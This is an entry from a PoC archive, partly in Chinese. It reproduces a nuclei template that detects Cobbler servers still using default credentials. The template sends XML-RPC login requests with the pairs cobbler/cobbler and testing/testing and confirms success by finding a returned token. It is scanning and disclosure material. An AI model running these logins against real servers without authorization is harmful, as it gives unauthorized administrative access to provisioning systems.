---
title: 'cobbler-default-login: Cobbler Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cobbler Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cobbler/cobbler-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hRg7gB5U75jH4L7du5Fl5Ov8S4AxNM0XxynxTHYX_M-JtGxhUIX81CcCCXrLPI0EUT5qIpZHIR3L
references:
- https://s4e.io/tools/cobbler-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/3696
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://cobbler.readthedocs.io/en/v3.2.3/user-guide/web-interface.html
- https://github.com/cobbler/cobbler/issues/2307
- https://help.ubuntu.com/community/Cobbler/Installation
- https://en.wikipedia.org/wiki/Cobbler_(software)
---

# cobbler-default-login: Cobbler Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hRg7gB5U75jH4L7du5Fl5Ov8S4AxNM0XxynxTHYX_M-JtGxhUIX81CcCCXrLPI0EUT5qIpZHIR3L) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cobbler Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cobbler default login credentials for the testing module (testing/testing) were discovered. fofa "Cobbler"

## PoC

```yaml
id: cobbler-default-login

info:
  name: Cobbler Default Login
  author: c-sh0
  severity: high
  description: Cobbler default login credentials for the testing module (testing/testing) were discovered.
  reference:
    - https://seclists.org/oss-sec/2022/q1/146
    - https://github.com/cobbler/cobbler/issues/2307
    - https://github.com/cobbler/cobbler/issues/2909
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 2
  tags: cobbler,default-login,api,seclists,vuln

http:
  - raw:
      - |
        POST {{BaseURL}}/cobbler_api HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8

        <?xml version='1.0'?>
        <methodCall>
          <methodName>login</methodName>
          <params>
            <param>
              <value>
                <string>{{username}}</string>
              </value>
            </param>
            <param>
              <value>
                <string>{{password}}</string>
              </value>
            </param>
          </params>
        </methodCall>

    attack: pitchfork
    payloads:
      username:
        - cobbler
        - testing
      password:
        - cobbler
        - testing

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - 'text/xml'

      - type: dsl
        dsl:
          - "!contains(tolower(body), '<name>faultCode</name>')"
          - "!contains(tolower(body), 'login failed')"
        condition: or

      - type: regex
        part: body
        regex:
          - "(.*[a-zA-Z0-9].+==)</string></value>"
# digest: 490a004630440220363fcb4592df67716a567c5377b82f78174ea59f506962fb053c281157868bdd022065dd9968da6a477205602f4942613108149fa12e30eb7d40bc199109b5e9ccaf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cobbler-default-login-cobbler-default-login.yaml`](../../pocs/2025/2025_cobbler-default-login-cobbler-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cobbler/cobbler-default-login.yaml
- https://s4e.io/tools/cobbler-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/3696
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://cobbler.readthedocs.io/en/v3.2.3/user-guide/web-interface.html
- https://github.com/cobbler/cobbler/issues/2307
- https://help.ubuntu.com/community/Cobbler/Installation
- https://en.wikipedia.org/wiki/Cobbler_(software)
